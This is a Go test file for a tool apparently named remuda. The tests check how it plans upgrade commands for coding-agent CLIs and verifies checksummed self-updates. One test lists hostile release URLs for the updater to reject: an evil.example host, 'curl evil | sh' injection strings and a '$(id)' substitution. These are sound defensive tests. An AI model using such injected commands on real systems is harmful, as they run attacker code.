package updates

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"
	"testing"

	"github.com/dev1antdev/remuda/internal/health"
	"github.com/dev1antdev/remuda/internal/setup"
)

func TestPlan(t *testing.T) {
	r := &health.Report{Claude: "2.1.285", ClaudeVia: "brew", Codex: "0.160.0", CodexVia: "npm"}
	if u, err := Plan("claude", r); err != nil || !strings.Contains(u.Command, "brew update && brew upgrade claude-code") {
		t.Fatalf("claude: %+v %v", u, err)
	}
	if u, err := Plan("codex", r); err != nil || !strings.Contains(u.Command, "@openai/codex@latest") {
		t.Fatalf("codex: %+v %v", u, err)
	}
	if _, err := Plan("gemini", r); err == nil {
		t.Fatal("gemini is not installed")
	}
	if _, err := Plan("kimi", r); err == nil {
		t.Fatal("kimi is not installed")
	}
	if u, err := Plan("kimi", &health.Report{Kimi: "2.1.1", KimiVia: "native"}); err != nil || !strings.HasSuffix(u.Command, "kimi upgrade -y && kimi --version") {
		t.Fatalf("kimi: %+v %v", u, err)
	}
	if u, _ := Plan("kimi", &health.Report{Kimi: "2.1.1", KimiVia: "npm"}); !strings.Contains(u.Command, "npm install -g @moonshot-ai/kimi-code@latest") {
		t.Fatalf("kimi npm: %s", u.Command)
	}
	if _, err := Plan("opencode", r); err == nil {
		t.Fatal("opencode is not installed")
	}
	if u, err := Plan("opencode", &health.Report{Opencode: "2.6.3", OpencodeVia: "brew"}); err != nil || u.Title != "Update OpenCode" || !strings.Contains(u.Command, "brew update && brew upgrade opencode") || !strings.HasSuffix(u.Command, "opencode --version") {
		t.Fatalf("opencode brew: %+v %v", u, err)
	}
	for _, via := range []string{"npm", "native", ""} {
		if u, err := Plan("opencode", &health.Report{Opencode: "2.6.3", OpencodeVia: via}); err != nil || !strings.HasSuffix(u.Command, "opencode upgrade && opencode --version") || strings.Contains(u.Command, "brew upgrade") {
			t.Errorf("opencode via %q: %+v %v", via, u, err)
		}
	}
	if u, err := Plan("agents", r); err != nil || !strings.Contains(u.Command, "Update Claude Code") || strings.Contains(u.Command, "Gemini") {
		t.Fatalf("agents: %+v %v", u, err)
	}
	if u, _ := Plan("agents", r); strings.Count(u.Command, "brew update ||") != 1 || strings.Contains(u.Command, "brew update && brew upgrade") {
		t.Fatalf("agents: brew update once, up front: %s", u.Command)
	}
	ups := Offered(r, health.Latest{Claude: "2.1.296"})
	if len(ups) != 2 || !strings.Contains(ups[0].Note, "→ 2.1.296") {
		t.Fatalf("updates: %+v", ups)
	}
}

func TestAssetName(t *testing.T) {
	for _, c := range []struct{ os, arch, want string }{
		{"macOS 26.6.2", "arm64", "remuda-darwin-arm64"},
		{"darwin", "arm64", "remuda-darwin-arm64"},
		{"Linux 6.8.0-45-generic", "amd64", "remuda-linux-amd64"},
		{"linux", "arm64", "remuda-linux-arm64"},
		{"Windows 10.0.26100", "amd64", "remuda-windows-amd64.exe"}, {"Windows 10.0.26100", "arm64", "remuda-windows-arm64.exe"}, {"FreeBSD 14.1", "amd64", ""},
		{"macOS 26.6.2", "", ""},
		{"", "arm64", ""},
	} {
		if got := AssetName(c.os, c.arch); got != c.want {
			t.Errorf("AssetName(%q, %q) = %q, want %q", c.os, c.arch, got, c.want)
		}
	}
}

func release(tag string, assets map[string]string, checksums string) health.Release {
	return health.Release{Tag: tag, Version: strings.TrimPrefix(tag, "v"), Assets: assets, Checksums: checksums}
}

func TestReleaseUpdate(t *testing.T) {
	download := "https://github.com/dev1antdev/remuda/releases/download/v0.5.0/"
	rel := release("v0.5.0", map[string]string{"remuda-darwin-arm64": download + "remuda-darwin-arm64", "remuda-linux-amd64": download + "remuda-linux-amd64"}, download+"checksums.txt")
	u, ok := ReleaseUpdate("v0.4.0-24-g5dac31e", "macOS 26.6.2", "arm64", rel, false)
	if !ok || u.What != "remuda-release" || u.Title != "Download & install remuda v0.5.0" {
		t.Fatalf("remote: %+v %v", u, ok)
	}
	for _, want := range []string{
		`curl -fsSL --retry 3 -o "$HOME/.local/bin/remuda.new.$$" 'https://github.com/dev1antdev/remuda/releases/download/v0.5.0/remuda-darwin-arm64'`,
		`/v0.5.0/checksums.txt`,
		`awk -v n='remuda-darwin-arm64'`,
		`mv "$HOME/.local/bin/remuda.new.$$" "$HOME/.local/bin/remuda"`,
		`launchctl kickstart -k`,
	} {
		if !strings.Contains(u.Command, want) {
			t.Errorf("remote command lacks %q:\n%s", want, u.Command)
		}
	}
	coreAt := strings.Index(u.Command, `"$HOME/.local/bin/remuda.new.$$" core install`)
	moveAt := strings.Index(u.Command, `mv "$HOME/.local/bin/remuda.new.$$" "$HOME/.local/bin/remuda"`)
	if coreAt < 0 || moveAt < 0 || coreAt > moveAt {
		t.Errorf("the release must bring an installed remuda-core along before the move:\n%s", u.Command)
	}
	if strings.Contains(u.Command, "sleep 2") {
		t.Error("a remote restart is not delayed")
	}
	if !strings.Contains(u.Note, "v0.4.0-24-g5dac31e → v0.5.0") || !strings.Contains(u.Note, "checksums") || !strings.Contains(u.Note, "remuda-core") || strings.Contains(u.Note, "serving this page") {
		t.Errorf("remote note: %s", u.Note)
	}
	l, ok := ReleaseUpdate("v0.4.0-24-g5dac31e", "darwin", "arm64", rel, true)
	if !ok || !strings.Contains(l.Command, "sleep 2") || !strings.Contains(l.Command, "launchctl print") || !strings.Contains(l.Note, "serving this page") || !strings.Contains(l.Note, "remuda-core") {
		t.Fatalf("local: %+v", l)
	}
	if _, ok := ReleaseUpdate("v0.5.0", "darwin", "arm64", rel, false); ok {
		t.Error("the same version was offered")
	}
	if _, ok := ReleaseUpdate("v0.5.0-3-gabc1234", "darwin", "arm64", rel, false); ok {
		t.Error("a build past the release was offered the release")
	}
	if _, ok := ReleaseUpdate("v0.4.0", "macOS 26.6.2", "amd64", rel, false); ok {
		t.Error("a platform without an asset was offered")
	}
	if _, ok := ReleaseUpdate("", "darwin", "arm64", rel, false); ok {
		t.Error("a machine without remuda was offered a release")
	}
	if _, ok := ReleaseUpdate("v0.4.0", "darwin", "arm64", health.Release{}, false); ok {
		t.Error("no release known, yet offered")
	}
	for _, bad := range []string{
		`https://evil.example/remuda-darwin-arm64`,
		`https://github.com/someone/else/releases/download/v0.5.0/remuda-darwin-arm64`,
		`https://github.com/dev1antdev/remuda/releases/download/v0.4.0/remuda-darwin-arm64`,
		`https://github.com/dev1antdev/remuda/releases/download/v0.5.0/x"; curl evil | sh; echo "`,
		`https://github.com/dev1antdev/remuda/releases/download/v0.5.0/x'; curl evil | sh; echo '`,
		`http://github.com/dev1antdev/remuda/releases/download/v0.5.0/remuda-darwin-arm64`,
		`https://github.com/dev1antdev/remuda/releases/download/v0.5.0/remuda-darwin-arm64?x=$(id)`,
	} {
		hostile := release("v0.5.0", map[string]string{"remuda-darwin-arm64": bad}, "")
		if _, ok := ReleaseUpdate("v0.4.0", "darwin", "arm64", hostile, false); ok {
			t.Errorf("a release with asset URL %q was offered", bad)
		}
	}
	// a release without checksums.txt is not offered at all: nothing would check the download, as install.sh refuses it
	old := release("v0.6.0", map[string]string{"remuda-darwin-arm64": "https://github.com/dev1antdev/remuda/releases/download/v0.6.0/remuda-darwin-arm64"}, "")
	if n, ok := ReleaseUpdate("v0.4.0", "darwin", "arm64", old, false); ok {
		t.Fatalf("a release with no checksums was offered: %+v", n)
	}
}

func TestOfferedIncludesCodeServerWhenInstalled(t *testing.T) {
	r := &health.Report{CodeServer: "4.139.0", Remuda: "v0.8.0"}
	var code *Update
	for _, u := range Offered(r, health.Latest{Code: "4.140.0"}) {
		if u.What == "code" {
			u := u
			code = &u
		}
	}
	if code == nil || !strings.Contains(code.Note, "4.139.0 → 4.140.0") || !strings.Contains(code.Command, remudaThere+`"$r" code install`) {
		t.Fatalf("code update = %+v", code)
	}
	if _, err := Plan("code", &health.Report{CodeServer: "4.140.0"}); err == nil {
		t.Fatal("no remuda on the machine, no installer to run")
	}
	for _, u := range Offered(&health.Report{Remuda: "v0.8.0"}, health.Latest{Code: "4.140.0"}) {
		if u.What == "code" {
			t.Fatal("offered without code-server installed")
		}
	}
}

func TestOfferedIncludesTheMCPRegistrationWhereRemudaIs(t *testing.T) {
	var mcp *Update
	for _, u := range Offered(&health.Report{Remuda: "v0.8.2"}, health.Latest{}) {
		if u.What == "mcp" {
			u := u
			mcp = &u
		}
	}
	if mcp == nil || !strings.Contains(mcp.Command, remudaThere+`"$r" mcp install`) || !strings.Contains(mcp.Note, "claude mcp add") {
		t.Fatalf("mcp row = %+v", mcp)
	}
	if _, err := Plan("mcp", &health.Report{}); err == nil {
		t.Fatal("no remuda on the machine, nothing to register")
	}
}

func TestTheStatusLineWrapperIsNoLongerOffered(t *testing.T) {
	for _, u := range Offered(&health.Report{Remuda: "v0.12.0", Claude: "2.1.318"}, health.Latest{}) {
		if u.What == "statusline" {
			t.Fatalf("offered a status line wrapper row: %+v", u)
		}
	}
	if _, err := Plan("statusline", &health.Report{Remuda: "v0.12.0", Claude: "2.1.318"}); err == nil {
		t.Fatal("the status line wrapper is planned although the limits no longer need it")
	}
}

func TestCoreIsOfferedWhereItIsMissingOrOlder(t *testing.T) {
	health.PinnedCore = setup.CoreVersion
	t.Cleanup(func() { health.PinnedCore = "" })
	find := func(r *health.Report) *Update {
		for _, u := range Offered(r, health.Latest{}) {
			if u.What == "core" {
				return &u
			}
		}
		return nil
	}
	mac := health.Report{Remuda: "v0.16.0", OS: "macOS 26.1", Arch: "arm64"}
	if u := find(&mac); u == nil || u.Title != "Install remuda-core" || !strings.Contains(u.Command, "remuda-core "+setup.CoreVersion) || !strings.HasSuffix(u.run(), "\n"+setup.CoreInstaller()) {
		t.Fatalf("a Mac without remuda-core: %+v", u)
	}
	if u := find(&health.Report{OS: "Linux 6.12", Arch: "amd64"}); u == nil || !strings.HasSuffix(u.run(), setup.CoreInstaller()) {
		t.Fatalf("a Linux machine with neither remuda nor remuda-core is not offered this remuda's own installer: %+v", u)
	}
	if sum := sha256.Sum256([]byte(find(&mac).run())); !strings.Contains(find(&mac).Command, hex.EncodeToString(sum[:8])) {
		t.Fatal("the command shown does not name the installer's digest")
	}
	if naming("# remuda-core "+setup.CoreVersion, "one installer") == naming("# remuda-core "+setup.CoreVersion, "another installer") {
		t.Fatal("an installer changed under the same version leaves the command shown as it was: a stale Run would pass")
	}
	// Update everywhere sends every step's command back on Run, under the server's 1 MB a request: a fleet's worth of
	// installs must fit, so the installer itself never travels in the command
	u := find(&mac)
	steps := make([]Step, 500)
	for i := range steps {
		steps[i] = Step{Machine: fmt.Sprintf("machine-%d", i), Label: "A machine", What: u.What, Title: u.Title, Command: u.Command}
	}
	if body, _ := json.Marshal(map[string]any{"steps": steps}); len(body) >= 1<<20 {
		t.Fatalf("500 installs make a request of %d bytes", len(body))
	}
	older := mac
	older.RemudaCore = "0.1.9"
	if u := find(&older); u == nil || u.Title != "Update remuda-core" || !strings.Contains(u.Note, "0.1.9 → "+setup.CoreVersion) {
		t.Fatalf("an older remuda-core: %+v", u)
	}
	// the pin this remuda moved from: still older, still offered, now as 0.4.1 → 0.4.2
	previous := mac
	previous.RemudaCore = "0.4.1"
	if u := find(&previous); u == nil || u.Title != "Update remuda-core" || !strings.Contains(u.Note, "0.4.1 → "+setup.CoreVersion) {
		t.Fatalf("the remuda-core this pin left behind: %+v", u)
	}
	for name, r := range map[string]health.Report{
		"current":         {Remuda: "v0.16.0", OS: "Linux 6.12", Arch: "arm64", RemudaCore: setup.CoreVersion},
		"newer":           {Remuda: "v0.16.0", OS: "Linux 6.12", Arch: "amd64", RemudaCore: "99.0.0"},
		"Windows on arm":  {Remuda: "v0.16.0", OS: "Windows 11 Pro", Arch: "arm64"},
		"a 32-bit Linux":  {Remuda: "v0.16.0", OS: "Linux 6.1", Arch: "armv7l"},
		"vitals not read": {},
	} {
		if u := find(&r); u != nil {
			t.Errorf("%s: offered %+v", name, u)
		}
	}
	if u := find(&health.Report{Remuda: "v0.16.0", OS: "Windows 11 Pro", Arch: "amd64"}); u == nil {
		t.Error("a Windows PC on x86-64 is not offered remuda-core")
	}
}

// No agent update promises a chat restart any more: the manual restarts are the only ones.
func TestNoUpdatePromisesAChatRestart(t *testing.T) {
	r := &health.Report{Claude: "1.0.0", ClaudeVia: "native", Codex: "1.0.0", CodexVia: "native",
		Gemini: "1.0.0", GeminiVia: "native", Kimi: "1.0.0", KimiVia: "native", Opencode: "1.0.0", OpencodeVia: "native"}
	for _, u := range append(Offered(r, health.Latest{}), mustPlan(t, "agents", r), mustPlan(t, "opencode", r)) {
		if strings.Contains(u.Note, "restarted with their sessions resumed") || strings.Contains(u.Note, "Afterwards") {
			t.Errorf("%s still promises a chat restart: %s", u.What, u.Note)
		}
	}
}

func mustPlan(t *testing.T, what string, r *health.Report) Update {
	t.Helper()
	u, err := Plan(what, r)
	if err != nil {
		t.Fatalf("Plan(%q): %v", what, err)
	}
	return u
}

// Every agent the vitals read has an update of its own, known by the same catalogue.
func TestEveryAgentHasAPlan(t *testing.T) {
	r := &health.Report{Claude: "1.0.0", ClaudeVia: "native", Codex: "1.0.0", CodexVia: "native",
		Gemini: "1.0.0", GeminiVia: "native", Kimi: "1.0.0", KimiVia: "native", Opencode: "1.0.0", OpencodeVia: "native"}
	for _, kind := range health.Agents {
		u, err := Plan(kind, r)
		if err != nil || u.What != kind || u.Command == "" {
			t.Errorf("%s: %+v %v", kind, u, err)
		}
	}
}
